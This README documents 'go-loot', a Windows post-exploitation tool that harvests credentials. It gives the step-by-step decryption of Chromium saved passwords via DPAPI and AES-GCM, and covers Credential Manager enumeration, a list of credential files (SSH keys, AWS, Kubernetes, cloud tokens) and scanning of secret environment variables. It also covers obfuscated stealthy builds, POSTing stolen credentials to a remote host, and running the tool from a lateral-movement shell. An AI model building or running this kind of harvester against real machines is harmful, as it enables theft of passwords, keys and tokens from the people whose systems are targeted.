# go-loot — Windows Credential Harvester

Post-exploitation credential harvester for Windows. Extracts plaintext and encrypted credentials from Chromium-based browsers, Firefox, Windows Credential Manager, credential files on disk, and environment variables. Outputs as formatted text or JSON, with optional piping to pentest-notes.

---

## Table of Contents

1. [Overview](#overview)
2. [Build](#build)
3. [Flags](#flags)
4. [Harvesting Methods](#harvesting-methods)
5. [Output Formats](#output-formats)
6. [pentest-notes Integration](#pentest-notes-integration)
7. [Examples](#examples)
8. [Architecture](#architecture)

---

## Overview

go-loot runs all enabled sources concurrently, deduplicates results, and prints a unified credential list. It targets the running user's context — no elevation is required for browser credentials, CredMan, files, or environment variables. HKLM registry and certain API calls may require admin.

**DPAPI note:** Browser master key decryption and CredMan blob decryption use `CryptUnprotectData` in the current user's security context. Running as another user's process (e.g. via SYSTEM) will fail to decrypt those values.

---

## Build

Windows only:

```bash
CGO_ENABLED=0 GOOS=windows GOARCH=amd64 \
  garble -seed=random -literals build \
  -ldflags="-s -w -H windowsgui" \
  -o go-loot.exe ./cmd/go-loot/
```

> Requires `garble` for obfuscation: `go install mvdan.cc/garble@latest`

---

## Flags

### Source Control (all sources enabled by default)

| Flag | Description |
|------|-------------|
| `-no-browser` | Skip Chromium and Firefox credential harvesting |
| `-no-credman` | Skip Windows Credential Manager |
| `-no-files` | Skip credential file scanning |
| `-no-env` | Skip environment variable scanning |

### Output

| Flag | Default | Description |
|------|---------|-------------|
| `-out <path>` | *(stdout)* | Write output to file |
| `-json` | false | Emit JSON array instead of formatted text |

### pentest-notes Integration

| Flag | Default | Description |
|------|---------|-------------|
| `-pipe <url>` | — | POST results to pentest-notes (e.g. `http://127.0.0.1:8080`) |
| `-token <tok>` | — | JWT token (required with `-pipe`) |
| `-target <host>` | — | Target identifier for pentest-notes entry (required with `-pipe`) |

---

## Harvesting Methods

### 1. Chromium-Based Browsers

**Supported:** Google Chrome, Microsoft Edge, Brave

**Location:** `%LOCALAPPDATA%\{Google\Chrome,Microsoft\Edge,BraveSoftware\Brave-Browser}\User Data`

**Decryption flow:**
1. Read `Local State` JSON → extract `os_crypt.encrypted_key` (base64)
2. Strip `DPAPI` prefix (first 5 bytes), base64-decode remainder
3. Decrypt with `CryptUnprotectData` → AES-256 master key
4. Open `Login Data` SQLite: `SELECT origin_url, username_value, password_value FROM logins`
5. Decrypt each `password_value`:
   - **Modern (v10/v11):** strip 3-byte `v10` header, read 12-byte nonce, decrypt AES-GCM with master key
   - **Legacy:** `CryptUnprotectData` directly on the blob

**Profiles scanned:** `Default`, `Profile 1`, `Profile 2`, `Profile 3`

**SQLite access:** The `Login Data` file is copied to a temp location before opening to avoid `SQLITE_BUSY` from a running browser.

---

### 2. Firefox

**Location:** `%APPDATA%\Mozilla\Firefox\Profiles\*`

**Data source:** `logins.json` — `encryptedUsername`, `encryptedPassword`, `hostname`

Firefox credentials are encrypted with NSS/3DES using the profile key database (`key4.db`). go-loot extracts and reports the encrypted blobs; offline decryption can be performed with `firefox_decrypt` or `firepwd`.

---

### 3. Windows Credential Manager

**API:** `CredEnumerateW` (advapi32.dll)

**Credential type:** `CRED_TYPE_GENERIC` (1) — stores browser-saved passwords, app tokens, cached domain credentials.

Fields extracted:
- `TargetName` — URL or resource identifier
- `UserName` — username associated with the credential
- `CredentialBlob` — plaintext password (binary blobs reported as byte count)

---

### 4. Credential Files

Scans `%USERPROFILE%` for known credential file paths:

| File | Contents |
|------|----------|
| `.ssh/id_rsa`, `id_ed25519`, `id_ecdsa`, `id_dsa` | SSH private keys |
| `.ssh/known_hosts` | SSH known host entries (hostnames) |
| `.aws/credentials` | AWS access key ID + secret |
| `.git-credentials` | Git stored credentials (https://user:pass@host) |
| `AppData\Roaming\composer\auth.json` | Composer (PHP) credentials |
| `.config\gh\hosts.yml` | GitHub CLI token |
| `.kube\config` | Kubernetes cluster credentials |
| `.npmrc` | npm registry auth token |
| `.pypirc` | PyPI upload credentials |
| `AppData\Roaming\gcloud\application_default_credentials.json` | GCP service account key |

File contents are reported verbatim (up to a reasonable size limit).

---

### 5. Environment Variables

Scans all process environment variables. Any variable whose name contains one of the following keywords is reported:

```
PASSWORD   PASSWD     SECRET     TOKEN
API_KEY    APIKEY     ACCESS_KEY AUTH
CREDENTIAL PRIVATE_KEY
AWS_*      AZURE_*    GCP_*
DATABASE_URL           PGPASSWORD  MYSQL_PWD
```

---

## Output Formats

### Text (default)

```
[+] Found 4 credential(s):

  [1] Source:   chrome
      URL:      https://accounts.google.com
      Username: alice@example.com
      Password: hunter2
      Note:

  [2] Source:   credman
      URL:      MicrosoftOffice16_Data:orgid:...
      Username: alice@corp.com
      Password: Summer2024!
      Note:

  [3] Source:   files
      URL:      .aws/credentials
      Username: aws_access_key_id
      Password: AKIAIOSFODNN7EXAMPLE
      Note:     AKIAIOSFODNN7EXAMPLE / wJalrXUtnFEMI/K7MDENG...

  [4] Source:   env
      URL:
      Username: DATABASE_URL
      Password: postgres://admin:s3cr3t@db.internal:5432/prod
      Note:
```

### JSON

```json
[
  {
    "source":   "chrome",
    "url":      "https://accounts.google.com",
    "username": "alice@example.com",
    "password": "hunter2",
    "note":     ""
  }
]
```

---

## pentest-notes Integration

With `-pipe`, all harvested credentials are POSTed to pentest-notes after collection:

```bash
go-loot.exe -pipe http://192.168.1.10:8080 -token eyJ... -target DESKTOP-ABC123
```

The payload uses `tool=go-loot`, `command=go-loot.exe`, and the full text output as the command output. The target identifier links the finding to the correct host entry in pentest-notes.

---

## Examples

### Harvest everything, print to console

```
go-loot.exe
```

### Browsers only, JSON output to file

```
go-loot.exe -no-credman -no-files -no-env -json -out creds.json
```

### Files and environment variables only

```
go-loot.exe -no-browser -no-credman
```

### Send to pentest-notes

```
go-loot.exe -pipe http://10.10.10.1:8080 -token eyJhbGci... -target WS01
```

### Run from a WinRM / lateral movement shell

```
# From go-exec or go-move:
.\go-loot.exe -json -out C:\Windows\Temp\l.json
# Then pull the file back
type C:\Windows\Temp\l.json
```

---

## Architecture

```
go-loot/
├── cmd/go-loot/
│   └── main.go          # Flag parsing, source aggregation, output dispatch
└── internal/loot/
    ├── types.go          # Credential struct {Source, URL, Username, Password, Note}
    ├── browser.go        # Chromium (Chrome/Edge/Brave) + Firefox harvesting
    ├── credman.go        # CredEnumerateW — Windows Credential Manager
    ├── dpapi.go          # CryptUnprotectData wrapper (user-context DPAPI decryption)
    ├── files.go          # Credential file scanner + environment variable harvesting
    └── output.go         # Text/JSON formatting, pentest-notes pipe client
```

### DPAPI Details

`dpapi.go` calls `CryptUnprotectData` via `golang.org/x/sys/windows`. The call is made in the current thread's security context — decryption succeeds only when running as the same user who encrypted the data. This is the standard restriction for all user-context DPAPI operations.

### SQLite Without CGO

Browser `Login Data` databases are opened with `modernc.org/sqlite` — a pure Go SQLite3 implementation that requires no CGO and produces a fully static binary.

### Dependencies

| Module | Version | Purpose |
|--------|---------|---------|
| `golang.org/x/sys` | v0.18.0 | Windows API (DPAPI, CredMan) |
| `modernc.org/sqlite` | v1.29.6 | SQLite without CGO |
